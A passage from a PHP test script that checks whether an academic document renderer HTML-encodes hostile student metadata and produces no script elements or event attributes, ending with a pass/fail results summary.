                'academic_year','semester','status'], $payload);
            $person['internship'] = ['start_date'=>$payload,'end_date'=>$payload,'enterprise_name'=>$payload];
            $person['reports'] = [['week_number'=>1,'report_paper'=>$payload,'report_product'=>$payload,
                'lecturer_comment'=>$payload,'status'=>$payload]];
            $fields = array_fill_keys(array_keys($template['fields']), $payload);
            $doc = ['payload'=>['template'=>$template,'source'=>['metadata'=>$person,'rows'=>[$person]],
                'fields'=>$fields,'created_by'=>1,'created_at'=>$payload]];
            $html = \SmartThesis\Modules\Academic\Presentation\AcademicDocumentRenderer::html($doc);
            $encoded = htmlspecialchars($payload, ENT_QUOTES|ENT_SUBSTITUTE, 'UTF-8');
            assertTrue(str_contains($html,$encoded), 'Hostile metadata must survive as encoded text');
            $dom = new DOMDocument();
            $previous = libxml_use_internal_errors(true);
            try {
                assertTrue($dom->loadHTML($html), 'Rendered document must parse');
                $xpath = new DOMXPath($dom);
                assertTrue($xpath->query('//script|//img|//svg|//textarea')->length===0,
                    'Payload must not create executable elements');
                assertTrue($xpath->query('//@*[starts-with(translate(name(),"ABCDEFGHIJKLMNOPQRSTUVWXYZ","abcdefghijklmnopqrstuvwxyz"),"on")]')->length===0,
                    'Payload must not create event attributes');
            } finally { libxml_clear_errors(); libxml_use_internal_errors($previous); }
            if (str_contains($payload,"\n") && $fields) {
                assertTrue(str_contains($html,nl2br($encoded)), 'Paragraphs must encode before adding line breaks');
            }
        }
    }
});

// ─────────────────────────────────────────────────────────────
// RESULTS
// ─────────────────────────────────────────────────────────────
echo "\n============================================================\n";
echo "   RESULTS: {$passed}/{$total} passed, {$failed} failed\n";
echo "============================================================\n";

if ($failed > 0) {
    exit(1);
}
